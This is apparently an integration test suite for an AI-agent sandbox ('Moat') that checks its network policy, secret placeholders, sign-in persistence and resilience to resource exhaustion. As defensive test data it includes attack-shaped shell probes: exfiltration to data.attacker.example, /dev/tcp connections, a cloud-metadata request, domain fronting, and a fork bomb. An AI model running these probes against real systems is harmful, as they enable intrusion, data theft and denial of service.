//! Whole sessions: a real microVM, Moat's images, and the real npm, GitHub, Anthropic and OpenAI APIs at the other end of
//! the proxy. They need the internet and `make dist`, and on Linux KVM and the installed `moat-vmd`, and run as a user
//! without root: `make test-session`.
//!
//! No test needs an API key. The APIs refuse the made-up ones, which shows that the request got there.

#![allow(clippy::expect_used, clippy::panic, reason = "a test fails by panicking")]
#![cfg(any(target_os = "linux", target_os = "macos"))]

mod common;
#[path = "common/image.rs"]
mod image;

use std::fs;
use std::os::unix::fs::MetadataExt;
use std::process::{Command, Output, Stdio};
use std::sync::Arc;
use std::thread::JoinHandle;
use std::time::{Duration, Instant};

use moatvm_policy::{Mode, Preset};
use moatvm_session::agent::{self, Access, Agent, Provider};
use moatvm_session::sign_ins::SignIn;
use moatvm_session::{BASE_IMAGE, Outcome, Repository, Server, Session, Spec, User};

use common::{Project, Terminal, assert_clean, assert_hidden, command, from_env, get_image, machine, moat};
use image::with_programs;

/// It looks like a key, but Anthropic does not know it.
const KEY: &str = "sk-ant-api03-this-is-not-a-real-key";
const MINUTE: Duration = Duration::from_secs(60);

impl Project {
    /// A session that runs a shell script in place of Claude Code, with everything else as it is for Claude Code.
    fn session(&self, script: &str) -> Session {
        self.session_with(script, None)
    }

    fn repository(&self) -> Repository {
        Repository::open(&self.0, User::current().expect("user")).expect("repository")
    }

    fn session_with(&self, script: &str, sign_in: Option<&SignIn>) -> Session {
        let access = Access::ApiKey(KEY.to_owned());
        let mut agent = Agent::claude([], &access).expect("agent");
        agent.command = ["bash", "-c", script].map(str::to_owned).to_vec();
        // It never runs, so nobody has to install it.
        agent.install = None;
        let machine = machine();
        let spec = Spec {
            label: None,
            image: BASE_IMAGE.parse().expect("image"),
            agent,
            policy: agent::policy(
                None,
                &[Preset::Npm, Preset::GithubRead, Preset::Pypi, Preset::Apt, Preset::Go],
                &[],
                Mode::Deny,
                Some((Provider::Anthropic, &access)),
            )
            .expect("policy"),
            repository: self.repository(),
            scripts: Vec::new(),
            sign_in: sign_in.cloned(),
            outputs: None,
        };
        let server = Arc::new(Server::foreground());
        Session::start(&machine, spec, &server, &|step| eprintln!("{step:?}")).expect("start")
    }

    fn show(&self, outcome: &Outcome, file: &str) -> String {
        let branch = &outcome
            .result
            .as_ref()
            .expect("taken over")
            .as_ref()
            .expect("a result")
            .branch;
        self.sh(&format!("git show {branch}:{file}"))
    }
}

/// Runs a program as root, as the administrator would.
#[cfg(target_os = "linux")]
fn as_root(program: &str, args: &[&str]) -> Output {
    let sudo = std::env::var("MOAT_AS_ROOT").expect("MOAT_AS_ROOT is set by make test-session");
    let mut words = sudo.split_whitespace().chain([program]);
    let mut command = Command::new(words.next().expect("a program"));
    command.args(words).args(args).output().expect("run it")
}

/// Sends SIGTERM to this process after a while and returns when that was.
fn terminate_after(pause: Duration) -> JoinHandle<Instant> {
    std::thread::spawn(move || {
        std::thread::sleep(pause);
        let me = std::process::id().to_string();
        Command::new("kill").args(["-TERM", &me]).status().expect("kill");
        Instant::now()
    })
}

#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn an_agent_reaches_what_the_policy_allows_and_nothing_else() {
    let project = Project::new("network");
    // Every line of `results` is a name and what came out. A denial of the proxy has the header x-moat.
    let mut session = project.session(
        r#"
code() { name=$1; shift; echo "$name $(curl -sS -m 20 -o /tmp/body -D /tmp/head -w '%{http_code}' "$@" 2>/tmp/err) \
$(grep -ci '^x-moat' /tmp/head)" >>results; }
exec 2>log
works() { name=$1; shift; if "$@" >>log 2>&1; then echo "$name yes" >>results; else echo "$name no" >>results; fi; }
direct() { env -u http_proxy -u https_proxy -u HTTP_PROXY -u HTTPS_PROXY "$@"; }
key="x-api-key: $ANTHROPIC_API_KEY"; api=https://api.anthropic.com

works npm-install npm install --no-audit --no-fund --prefix /tmp/npm is-number@7.0.0
works npm-direct direct npm view is-number version
works git-clone git clone -q --depth 1 https://github.com/octocat/Hello-World /tmp/hello
works git-direct direct git ls-remote https://github.com/octocat/Hello-World
works python python3 -c 'import urllib.request as u; u.urlopen("https://registry.npmjs.org/is-number").read()'
works pip python3 -m pip download -q --no-deps -d /tmp/pip six
works apt direct curl -sS --fail -o /dev/null http://deb.debian.org/debian/dists/stable/InRelease
asks_nobody() { curl -sS "$1/moat-$RANDOM-$RANDOM.invalid/$2" | grep 'temporarily unavailable'; }
works go-mirror curl -sS --fail https://proxy.golang.org/golang.org/x/text/@v/v0.14.0.info
works go-mirror-asks-nobody asks_nobody https://proxy.golang.org x/@v/list
works go-checksums-ask-nobody asks_nobody https://sum.golang.org/lookup x@v1.0.0
code api -H "$key" -H 'anthropic-version: 2023-06-01' $api/v1/models
code api-bearer -H "authorization: Bearer $ANTHROPIC_API_KEY" -H 'anthropic-version: 2023-06-01' $api/v1/models

code foreign-key -H 'x-api-key: sk-ant-api03-somebody-else' $api/v1/models
code publish -X PUT -d '{}' https://registry.npmjs.org/moat-does-not-exist
code pypi-upload -d '{}' https://upload.pypi.org/legacy/
code gist -d '{}' https://api.github.com/gists
code fronting --connect-to example.com:443:registry.npmjs.org:443 https://example.com/
code fronting-host -H 'Host: example.com' https://registry.npmjs.org/
code other-host https://example.com/
works push git push -q https://github.com/octocat/Hello-World HEAD:refs/heads/moat
works dns-unknown getent hosts data.attacker.example
works dns-elsewhere python3 -c '
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(3)
s.sendto(b"\1\1\1\0\0\1\0\0\0\0\0\0\7example\3com\0\0\1\0\1", ("1.1.1.1", 53))
assert s.recv(512)[3] & 15 == 0'
works lan bash -c 'exec 3<>/dev/tcp/192.168.1.1/22'
works internet bash -c 'exec 3<>/dev/tcp/1.1.1.1/853'
works metadata direct curl -sS -m 5 --fail http://169.254.169.254/
env >env; id -u >id; git log --format=%s >history
exit 7
"#,
    );
    let exit = session.run().expect("run");
    let outcome = session.finish().expect("finish");
    assert_eq!(exit.code, 7);

    let results = project.show(&outcome, "results");
    let log = project.show(&outcome, "log");
    let want = [
        "npm-install yes",
        "npm-direct yes",
        "git-clone yes",
        "git-direct yes",
        "python yes",
        "pip yes",
        "apt yes",
        // Otherwise Google's servers had tried to resolve the name.
        "go-mirror yes",
        "go-mirror-asks-nobody yes",
        "go-checksums-ask-nobody yes",
        // The answer of the real API to a key it does not know. The placeholder was replaced, or the proxy had refused.
        "api 401 0",
        "api-bearer 401 0",
        "foreign-key 403 1",
        "publish 403 1",
        "pypi-upload 403 1",
        "gist 403 1",
        "fronting 000 0",
        "fronting-host 403 1",
        "other-host 000 1",
        "push no",
        "dns-unknown no",
        "dns-elsewhere no",
        "lan no",
        "internet no",
        "metadata no",
    ];
    let got: Vec<_> = results.lines().collect();
    assert_eq!(got, want, "{log}");

    let env = project.show(&outcome, "env");
    assert!(env.contains("ANTHROPIC_API_KEY=moat-placeholder-anthropic"), "{env}");
    assert_eq!(project.show(&outcome, "id"), "1000");
    assert_eq!(project.show(&outcome, "history"), "start");

    let text = fs::read_to_string(&outcome.log).expect("the log");
    for part in [
        r#""event":"session""#,
        r#""host":"registry.npmjs.org","path":"/moat-does-not-exist","decision":"deny""#,
        r#""name":"data.attacker.example","type":"A","answer":"denied""#,
        r#""event":"packet","reason":"denied","protocol":6,"destination":"192.168.1.1","port":22"#,
        r#""event":"firewall""#,
        r#""event":"end","exit":7,"branch":"moat/"#,
    ] {
        assert!(text.contains(part), "{part} is not in the log:\n{text}");
    }
    assert!(!text.contains(KEY) && !env.contains(KEY));
    // The log is only for the user.
    let metadata = fs::metadata(&outcome.log).expect("metadata");
    assert_eq!(metadata.mode() & 0o777, 0o600);
    assert_clean();
}

#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn work_comes_back_after_sigterm_and_what_runs_on_is_stopped() {
    let project = Project::new("sigterm");
    // A process that goes on changing the files, and an agent that has to be asked to stop.
    let script = r#"(trap '' HUP TERM; while :; do date +%N >busy; done) &
        echo one >work; git add work; git commit -qm one; echo two >work
        trap 'echo asked >asked; exit 5' TERM; while :; do sleep 0.1; done"#;
    let mut session = project.session(script);
    terminate_after(Duration::from_secs(4));
    let exit = session.run().expect("run");
    let outcome = session.finish().expect("finish");
    assert_eq!(exit.code, 5);
    assert_eq!(project.show(&outcome, "work"), "two");
    assert_eq!(project.show(&outcome, "asked"), "asked");
    assert_eq!(outcome.result.expect("taken over").expect("result").commits, 2);
    assert_clean();
}

/// The sign-in is there for the next session of the repository, but nothing else of the agent's, and only one at a time
/// has it.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn who_has_signed_in_once_stays_signed_in() {
    let project = Project::new("sign-in");
    let state = machine().state;
    let sign_in = SignIn::keep(&project.repository(), Provider::Anthropic, &state).expect("keep");
    let run = |script: &str| {
        let mut session = project.session_with(script, Some(&sign_in));
        assert_eq!(session.run().expect("run").code, 0, "{script}");
        session.finish().expect("finish")
    };
    let look =
        "{ ls -A ~/.claude; stat -c '%a %U' ~/.claude/.credentials.json; cat ~/.claude/.credentials.json; } >got 2>&1";

    let mut first = project.session_with(
        "ls /dev/vdc; ls ~/.claude && exit 1; mkdir ~/.claude; cd ~/.claude; echo a hook >settings.json; echo token >.credentials.json",
        Some(&sign_in),
    );
    assert_eq!(first.run().expect("run").code, 0);
    let outcome = run("ls /dev/vd? >got; mkdir ~/.claude; echo another >~/.claude/.credentials.json");
    assert_eq!(
        project.show(&outcome, "got"),
        "/dev/vda\n/dev/vdb",
        "the first one has it"
    );
    assert_eq!(first.finish().expect("finish").left_behind, [""; 0]);

    let outcome = run(look);
    assert_eq!(project.show(&outcome, "got"), ".credentials.json\n600 agent\ntoken");
    // With what the agent has renewed, however it is told to end.
    let mut third = project.session_with(
        "echo renewed >~/.claude/.credentials.json; trap 'exit 0' TERM; while :; do sleep 0.1; done",
        Some(&sign_in),
    );
    terminate_after(Duration::from_secs(3));
    assert_eq!(third.run().expect("run").code, 0);
    third.finish().expect("finish");
    let outcome = run(&format!("{look}; rm ~/.claude/.credentials.json"));
    assert!(project.show(&outcome, "got").ends_with("renewed"));
    let outcome = run("if [ -e ~/.claude ]; then echo signed in; else echo signed out; fi >got");
    assert_eq!(project.show(&outcome, "got"), "signed out");

    // On macOS this is another program than the one that has put the key into the keychain, as after an update.
    let forgotten = moat(&["sign-ins", "forget"]);
    let said = String::from_utf8_lossy(&forgotten.stderr);
    assert!(forgotten.status.success() && !said.contains("key"), "{forgotten:?}");
    assert_eq!(SignIn::all(&state).expect("list"), []);
    assert_clean();
}

/// The end of the work needs some space on the disk, which the agent must not have been able to use up.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn work_comes_back_from_a_full_disk() {
    let project = Project::new("disk");
    // Without writing gigabytes: the space is only taken. What is left after that is small enough to be written.
    let mut session = project.session(
        r#"echo one >work; git add work; git commit -qm one; echo two >work
        fallocate -l "$(df --output=avail -B1 / | tail -n 1)" /tmp/fill; cat /dev/zero >/tmp/rest 2>/dev/null
        if head -c 100000 /dev/zero >/tmp/more; then exit 9; fi 2>/dev/null; exit 4"#,
    );
    let exit = session.run().expect("run");
    let outcome = session.finish().expect("finish");
    assert_eq!(exit.code, 4, "the disk is full");
    assert_eq!(outcome.left_behind, [""; 0]);
    assert_eq!(project.show(&outcome, "work"), "two");
    assert_eq!(outcome.result.expect("taken over").expect("result").commits, 2);
    assert_clean();
}

/// The agent may run as long as it likes. But when it is told to end, it does, whatever it has done to the VM.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn a_fork_bomb_and_full_memory_do_not_hold_up_the_end() {
    let project = Project::new("bomb");
    let mut session = project.session(
        r#"python3 -c 'x = [bytearray(1 << 20) for _ in range(100000)]'; echo "memory $?" >memory
        git add .; git commit -qm before; (exec 3<>/dev/tcp/192.0.2.1/7777) 2>/dev/null; bomb() { bomb | bomb & }; bomb 2>/dev/null; sleep 1000"#,
    );
    // The denied connection just before the bomb shows in the log how far the agent is.
    let log = session.log().to_owned();
    let told = std::thread::spawn(move || {
        while !fs::read_to_string(&log).expect("the log").contains(r#""port":7777"#) {
            std::thread::sleep(Duration::from_millis(100));
        }
        terminate_after(Duration::from_secs(5)).join().expect("the time")
    });
    let _ = session.run();
    let outcome = session.finish().expect("finish");
    let took = told.join().expect("the time of the signal").elapsed();
    assert!(took < Duration::from_secs(60), "{took:?}");
    assert_eq!(project.show(&outcome, "memory"), "memory 137");
    assert_clean();
}

/// Runs `moat run` in the project, and returns the exit code, the output, what Moat said, and the log.
fn moat_run(project: &Project, args: &[&str], env: &[(&str, &str)]) -> (Option<i32>, String, String, String) {
    let output = command(from_env("MOAT"))
        .arg("run")
        .args(args)
        .current_dir(&project.0)
        .envs(env.iter().copied())
        .stdin(Stdio::null())
        .output()
        .expect("moat");
    let [out, err] = [output.stdout, output.stderr].map(|bytes| String::from_utf8_lossy(&bytes).into_owned());
    let log = err.split("log in ").nth(1).and_then(|rest| rest.lines().next());
    let log = log.map_or_else(String::new, |log| fs::read_to_string(log).expect("the log"));
    (output.status.code(), out, err, log)
}

/// The real agents. Moat's image has none, so Moat installs them in the VM, and what reads the output of the agent does not
/// see that. They find their API through the proxy, which says that the key is wrong. They ask for nothing that the policy
/// denies, so their settings are right.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn agents_are_installed_and_reach_their_apis() {
    for (agent, variable, key, args, package, says) in [
        (
            "claude",
            "ANTHROPIC_API_KEY",
            KEY,
            &["-p", "Say hello"][..],
            "@anthropic-ai/claude-code@latest",
            r#""path":"/v1/messages","decision":"allow""#,
        ),
        (
            "codex",
            "OPENAI_API_KEY",
            "sk-proj-this-is-not-a-real-key",
            &["exec", "Say hello"],
            "@openai/codex@latest",
            r#""path":"/v1/responses","decision":"allow""#,
        ),
    ] {
        let project = Project::new(agent);
        let args = [&[agent, "--"][..], args].concat();
        let (code, out, err, log) = moat_run(&project, &args, &[(variable, key)]);
        assert_eq!(code, Some(1), "{out}\n{err}\n{log}");
        let answer = format!("{out}{err}").to_lowercase();
        assert!(
            answer.contains("api key") && err.contains("has not changed anything"),
            "{out}\n{err}"
        );
        let told = format!("moat: This image has no {agent}. Installing {package} in the VM, for this session only.");
        assert!(
            err.contains(&told) && err.contains("may read packages from registry.npmjs.org"),
            "{err}"
        );
        assert!(err.contains("added ") && !out.contains("added "), "{out}\n{err}");
        for part in [
            r#","npm"]"#,
            &format!(r#""event":"setup","step":"npm install --global {package}","exit":0"#),
            says,
            r#""status":401"#,
        ] {
            assert!(log.contains(part), "{part} is not in the log:\n{log}");
        }
        for denial in [r#""decision":"deny""#, r#""answer":"denied""#, "connection_denied"] {
            assert!(!log.contains(denial), "{log}");
        }
        assert!(!log.contains(key) && !out.contains(key) && !err.contains(key));
        assert_clean();
    }
}

/// The user's version wins over the project's, and both are what npm installs.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn a_certain_version_of_an_agent_is_installed() {
    let project = Project::new("version");
    fs::write(project.0.join("moat.toml"), "[agents]\ncodex = \"0.179.0\"\n").expect("write");
    let key = [("OPENAI_API_KEY", "sk-not-real")];
    for (more, version) in [(&[][..], "0.179.0"), (&["--agent-version", "0.180.0"], "0.180.0")] {
        let args = [&["codex"][..], more, &["--", "--version"]].concat();
        let (code, out, err, log) = moat_run(&project, &args, &key);
        assert_eq!(code, Some(0), "{out}\n{err}");
        assert!(out.contains(version), "{out}\n{err}");
        let step = format!(r#""step":"npm install --global @openai/codex@{version}","exit":0"#);
        assert!(log.contains(&step), "{log}");
        assert_clean();
    }
}

/// Then nothing is installed, and npm stays closed.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn an_agent_that_is_in_the_image_is_used() {
    let project = Project::new("in-image");
    let script = r#"echo "$0 $1"; curl -sS https://registry.npmjs.org/is-number"#;
    let image = with_programs("session-image", &[("claude", script), ("codex", script)], "agent");
    let image = image.display().to_string();
    for (agent, variable) in [("claude", "ANTHROPIC_API_KEY"), ("codex", "OPENAI_API_KEY")] {
        let args = [agent, "--image", &image, "--", "hello"];
        let (code, out, err, log) = moat_run(&project, &args, &[(variable, "sk-not-real")]);
        assert_eq!(out, format!("/usr/local/bin/{agent} hello\n"), "{err}");
        assert!(code != Some(0) && err.contains("curl: "), "npm is open: {err}");
        assert!(
            !err.contains("Installing") && !log.contains(r#""event":"setup""#),
            "{err}\n{log}"
        );
        let closed = r#""host":"registry.npmjs.org","path":null,"decision":"deny""#;
        assert!(log.contains(closed), "{log}");
        assert_clean();
    }
    // The project's version is left out, the user's cannot be.
    fs::write(project.0.join("moat.toml"), "[agents]\nclaude = \"2.1.352\"\n").expect("write");
    let key = [("ANTHROPIC_API_KEY", "sk-not-real")];
    let (_, out, err, log) = moat_run(&project, &["claude", "--image", &image, "--", "hello"], &key);
    assert_eq!(out, "/usr/local/bin/claude hello\n", "{err}");
    assert!(err.contains("2.1.352 from moat.toml is not installed"), "{err}");
    assert!(!log.contains(r#""event":"setup""#), "{log}");
    let args = ["claude", "--image", &image, "--agent-version", "latest"];
    let (code, out, err, _) = moat_run(&project, &args, &key);
    assert_eq!((code, out.as_str()), (Some(125), ""), "{err}");
    assert!(err.contains("this image has its own claude"), "{err}");
    assert_clean();
}

/// On a machine that has nothing of Moat yet but the program: the image comes from the registry.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn the_first_start_downloads_the_image() {
    let project = Project::new("first");
    let state = project.0.join("state").display().to_string();
    let args = [
        "shell",
        "--",
        "-c",
        "id -un; command -v claude codex || echo none; git log --format=%s",
    ];
    let (code, out, err, log) = moat_run(&project, &args, &[("MOAT_STATE_DIR", &state)]);
    assert_eq!((code, out.as_str()), (Some(0), "agent\nnone\nstart\n"), "{err}");
    let digest = BASE_IMAGE.split_once('@').expect("a digest").1;
    assert!(log.contains(&format!(r#""image":"{digest}""#)), "{log}");
    let mut images = command(from_env("MOAT"));
    let output = images
        .arg("images")
        .env("MOAT_STATE_DIR", &state)
        .output()
        .expect("moat");
    let list = String::from_utf8_lossy(&output.stdout).into_owned();
    assert!(list.contains("ghcr.io/moatvm/base@sha256:"), "{list}");
}

/// Before there is a VM.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn an_agent_that_cannot_be_installed_ends_the_session() {
    let project = Project::new("no-agent");
    let key = [("ANTHROPIC_API_KEY", KEY)];
    let (code, out, err, _) = moat_run(&project, &["claude", "--image", "debian:13"], &key);
    assert_eq!((code, out.as_str()), (Some(125), ""), "{err}");
    assert!(
        err.contains("no claude, and no npm") && err.contains("agents.md#images"),
        "{err}"
    );
    let rule = "[[network.rule]]\nhost = \"registry.npmjs.org\"\naction = \"deny\"\n";
    fs::write(project.0.join("moat.toml"), rule).expect("write");
    let (code, out, err, _) = moat_run(&project, &["claude"], &key);
    assert_eq!((code, out.as_str()), (Some(125), ""), "{err}");
    assert!(
        err.contains("rule 1 of the policy denies @anthropic-ai/claude-code"),
        "{err}"
    );
    assert_clean();
}

/// The project's script comes first, then the user's, then the agent. If one fails, that is the end.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn scripts_prepare_the_vm() {
    let project = Project::new("setup");
    let mine = project.0.join("mine.sh");
    // Not executable here, and without a line that says what runs it.
    fs::write(
        &mine,
        "echo \"mine $(id -un) $PWD $HOME\" >>/tmp/order; echo made >made\n",
    )
    .expect("write");
    project.sh(
        r#"mkdir scripts; printf '#!/bin/bash\necho "project $(id -un) $PWD $HOME" >/tmp/order; chmod 666 /tmp/order; echo told\n' >scripts/a.sh
        chmod +x scripts/a.sh; printf '[setup]\nscript = "scripts/a.sh"\nuser = "root"\n' >moat.toml
        git add scripts moat.toml; git commit -qm setup"#,
    );
    let mine = mine.display().to_string();
    let args = ["shell", "--setup", &mine, "--", "-c", "cat /tmp/order; cat made"];
    let (code, out, err, log) = moat_run(&project, &args, &[]);
    let want = "project root /work /root\nmine agent /work /home/agent\nmade\n";
    assert_eq!((code, out.as_str()), (Some(0), want), "{err}\n{log}");
    assert!(
        err.contains("told\n") && err.contains("1 commit on the branch"),
        "{err}"
    );
    assert!(!log.contains("npm"), "nothing is installed for a shell: {log}");

    // What the VM gets is the commit.
    project.sh("printf '#!/bin/bash\necho left >left; exit 3\n' >scripts/a.sh");
    let args = [
        "shell",
        "--setup-user=root",
        "--setup",
        &mine,
        "--",
        "-c",
        "cat /tmp/order",
    ];
    let (code, out, err, _) = moat_run(&project, &args, &[]);
    assert_eq!(
        (code, out.as_str()),
        (Some(0), "project root /work /root\nmine root /work /root\n"),
        "{err}"
    );
    project.sh("git commit -qam fail");
    let branches = "git for-each-ref refs/heads/moat | wc -l";
    let before = project.sh(branches);
    let (code, out, err, log) = moat_run(&project, &["shell", "--", "-c", "echo agent"], &[]);
    assert_eq!((code, out.as_str()), (Some(125), ""), "{err}");
    assert!(err.contains("scripts/a.sh has failed with exit code 3"), "{err}");
    // The log has its end all the same, with what the firewall has stopped.
    for part in [
        r#""event":"setup","step":"scripts/a.sh","exit":3"#,
        r#""event":"firewall","denied":"#,
        r#""event":"end","exit":null,"branch":null"#,
    ] {
        assert!(log.contains(part), "{part} is not in the log:\n{log}");
    }
    assert_eq!(project.sh(branches), before, "there is no work of an agent");
    assert_clean();
}

/// A script that runs as root and uses Git does not keep the agent from committing, and leaves nothing of the user's own
/// script to read.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn the_agent_can_commit_after_scripts_of_root() {
    let project = Project::new("setup-root");
    project.sh(
        r#"printf '#!/bin/bash\nset -e\ngit config --global --add safe.directory /work\n' >root.sh
        echo 'for i in $(seq 200); do echo $i >f$i; done; ln -s /etc/passwd link; git add .' >>root.sh
        echo 'git -c user.name=R -c user.email=r@example.com commit -qm root' >>root.sh; chmod +x root.sh
        printf '[setup]\nscript = "root.sh"\nuser = "root"\n' >moat.toml; git add .; git commit -qm setup"#,
    );
    let mine = project.0.join("mine.sh");
    fs::write(&mine, "TOKEN=hunter2\n").expect("write");
    let script = r#"find . ! -user agent | wc -l; stat -c %U /etc/passwd; ls /run/moat-setup 2>&1 | grep -c 'No such file'
        for i in $(seq 50); do echo agent $i >g$i; done; git add g*; git commit -qm agent; git status --short"#;
    let mine = mine.display().to_string();
    let args = ["shell", "--setup", &mine, "--setup-user", "root", "--", "-c", script];
    let (code, out, err, log) = moat_run(&project, &args, &[]);
    assert_eq!((code, out.as_str()), (Some(0), "0\nroot\n1\n"), "{err}\n{log}");
    assert!(err.contains("2 commits on the branch"), "{err}");
    assert_clean();
}

/// Whether an agent that was just installed starts is found out on the terminal, so the user can end that if it hangs.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn an_installed_agent_that_hangs_can_be_interrupted() {
    let project = Project::new("hangs");
    let npm = r##"printf '%s\n' '#!/bin/sh' 'echo it hangs; sleep 1000' >/usr/local/bin/claude; chmod 755 /usr/local/bin/claude"##;
    let image = with_programs("session-image-hangs", &[("npm", npm)], "agent");
    let mut run = command(from_env("MOAT"));
    run.args(["run", "claude", "--image"])
        .arg(image)
        .current_dir(&project.0);
    run.env("ANTHROPIC_API_KEY", KEY).env("TERM", "xterm-256color");
    let mut terminal = Terminal::new(30, 200, run);
    terminal.wait_for("it hangs");
    let start = Instant::now();
    terminal.type_in(b"\x03");
    terminal.wait_for("was interrupted, so the session ends");
    assert_eq!(terminal.finish(MINUTE).code(), Some(125));
    assert!(start.elapsed() < Duration::from_secs(20), "{:?}", start.elapsed());
    assert_clean();
}

/// Any program can be the agent, with the user's secrets, and the policy still says what it may do with them.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn a_command_has_its_secrets_and_its_hosts() {
    let project = Project::new("command");
    let script = r#"echo "$TOKEN"; code() { curl -sS -o /dev/null -w '%{http_code}\n' "$@" 2>/dev/null; }
        code -H "authorization: Bearer $TOKEN" https://api.github.com/user
        code -H "authorization: Bearer $TOKEN" -d '{}' https://api.github.com/gists
        code https://example.com/; code https://example.org/; echo hello >new; exit 3"#;
    let args = [
        "--policy=github-read",
        "--secret=TOKEN=api.github.com",
        "--allow=example.com",
        "--",
        "bash",
        "-c",
        script,
    ];
    let (code, out, err, log) = moat_run(&project, &args, &[("TOKEN", "ghp_not_a_real_token")]);
    assert_eq!(code, Some(3), "{out}\n{err}\n{log}");
    let lines: Vec<_> = out.lines().collect();
    // GitHub does not know the token, and says so.
    assert_eq!(lines[1..], ["401", "403", "200", "000"], "{out}\n{err}\n{log}");
    assert!(lines[0].starts_with("moat-placeholder-"), "{out}");
    let branch = project.sh("git for-each-ref --format='%(refname:short)' refs/heads/moat");
    assert_eq!(project.sh(&format!("git show {branch}:new")), "hello");
    assert!(![out, err, log].iter().any(|text| text.contains("ghp_not_a_real_token")));
    assert_clean();
}

/// Files that are not in Git, from a program, from a session that runs, and from a commit that somebody has reviewed.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn files_come_back_besides_the_commits() {
    let project = Project::new("output");
    let policy = "[output]\npaths = [\"dist\", \"coverage\"]\n";
    fs::write(project.0.join("moat.toml"), policy).expect("write");
    project.sh("git add .; git commit -qm policy");
    let files = |err: &str| -> String {
        let dir = err
            .rsplit(" in /")
            .next()
            .and_then(|rest| rest.split(". The VM").next());
        let dir = format!("/{}", dir.unwrap_or_else(|| panic!("{err}")));
        let shown = project.sh(&format!(
            "cd '{dir}'; find . -type f | LC_ALL=C sort | while read -r f; do echo $f; cat $f; done"
        ));
        fs::remove_dir_all(dir).expect("remove");
        shown
    };
    let run = |options: &[&str], script: &str| {
        let args = [options, &["--", "bash", "-c", script]].concat();
        let (code, out, err, log) = moat_run(&project, &args, &[]);
        assert_clean();
        eprintln!("{code:?} {out}\n{err}\n{log}");
        (code, err)
    };

    // The agent changes the source, and what it builds is not in the branch. A failure keeps the report.
    let build = "mkdir -p dist; cp source dist/app; chmod +x dist/app; ln dist/app dist/same";
    let (code, err) = run(
        &["--out=report"],
        &format!("echo reviewed >source; {build}; echo no >report; exit 3"),
    );
    assert_eq!(code, Some(3));
    assert!(err.contains("nothing came back of coverage"), "{err}");
    assert_eq!(files(&err), "./dist/app\nreviewed\n./dist/same\nreviewed\n./report\nno");
    let branch = project.sh("git for-each-ref --format='%(refname:short)' refs/heads/moat");
    assert_eq!(project.sh(&format!("git diff --name-only main {branch}")), "source");

    // The clean build of exactly that.
    let dir = std::env::temp_dir().join(format!("moat-session-out-{}", std::process::id()));
    let to = dir.display().to_string();
    let (code, err) = run(&["--rev", &branch, "--out", "dist/", "--out-dir", &to], build);
    assert_eq!(code, Some(0), "{err}");
    assert!(
        err.contains(&format!(
            "the commit {}",
            project.sh(&format!("git rev-parse {branch}"))
        )),
        "{err}"
    );
    assert!(err.contains("has not changed anything"), "{err}");
    assert_eq!(files(&err), "./dist/app\nreviewed\n./dist/same\nreviewed");
    assert!(!dir.exists(), "it was there");

    // Only what the user has named has to be there.
    assert_eq!(run(&[], "true").0, Some(0));
    let (code, err) = run(&["--out", "dist"], "ln -s /etc dist");
    assert_eq!(code, Some(125));
    assert!(
        err.contains("nothing came back of dist") && err.contains("a symbolic link"),
        "{err}"
    );

    // The files are there although the agent has destroyed the repository.
    let (code, err) = run(&["--out", "dist"], "mkdir dist; echo 1 >dist/a; rm -rf .git");
    assert_eq!(code, Some(125));
    assert!(err.contains("fetch the result from the VM"), "{err}");
    assert_eq!(files(&err), "./dist/a\n1");

    // While it runs. The end has a directory of its own.
    let mut session =
        project.session("mkdir dist; echo 1 >dist/a; touch /tmp/ready; until [ -e /tmp/go ]; do sleep 0.1; done");
    let name = session.branch().replace("moat/", "");
    let runs = std::thread::spawn(move || {
        assert_eq!(session.run().expect("run").code, 0);
        session.finish().expect("finish")
    });
    let start = Instant::now();
    while !moat(&["exec", "--", "test", "-e", "/tmp/ready"]).status.success() {
        assert!(start.elapsed() < MINUTE, "it does not start");
        std::thread::sleep(Duration::from_millis(200));
    }
    let mut saw = Vec::new();
    for (paths, code) in [(&["dist"][..], 0), (&["dist/a", "none"], 125), (&["none"], 125)] {
        let output = moat(&[&["get", &name], paths].concat());
        saw.push(String::from_utf8_lossy(&output.stderr).into_owned());
        assert_eq!(output.status.code(), Some(code), "{saw:?}");
    }
    let list = String::from_utf8(moat(&["outputs"]).stdout).expect("UTF-8");
    assert!(
        list.contains(&format!("{name}-2")) && list.contains(&format!("{name}-3")),
        "{list}"
    );
    let prune = || moat(&["outputs", "prune", "--older-than", "0"]).status.success();
    assert!(prune(), "those of a session that runs stay");
    assert_eq!(
        (files(&saw[0]), files(&saw[1])),
        ("./dist/a\n1".to_owned(), "./dist/a\n1".to_owned())
    );
    assert!(moat(&["exec", "--", "touch", "/tmp/go"]).status.success());
    let outcome = runs.join().expect("the session");
    assert!(outcome.outputs.is_none(), "this one was not asked for any");
    assert!(prune());
    assert_eq!(
        fs::read_dir(machine().state.join("outputs")).expect("outputs").count(),
        0
    );
    assert_clean();
}

/// What a session has done can still be seen when it is over, until somebody removes it.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn the_log_of_a_session_is_shown_and_removed() {
    let project = Project::new("log");
    let script = "curl -sS https://example.com/; curl -sS https://api.github.com/zen; \
                  curl -sS -d '{}' https://api.github.com/gists; exit 0";
    let args = ["--policy=github-read", "--", "bash", "-c", script];
    let (code, out, err, log) = moat_run(&project, &args, &[]);
    assert_eq!(code, Some(0), "{out}\n{err}\n{log}");
    let name = err
        .split("session moat/")
        .nth(1)
        .and_then(|rest| rest.get(..6))
        .expect("the name");

    let show = |args: &[&str]| {
        let output = moat(args);
        assert!(output.status.success(), "{output:?}");
        String::from_utf8(output.stdout).expect("UTF-8")
    };
    let all = show(&["log", name, "--follow"]);
    let first = format!("session {name}, ");
    assert!(all.starts_with(&first) && all.contains(", bash in /"), "{all}");
    assert!(all.contains("GET https://api.github.com/zen"), "{all}");
    assert!(
        all.lines()
            .last()
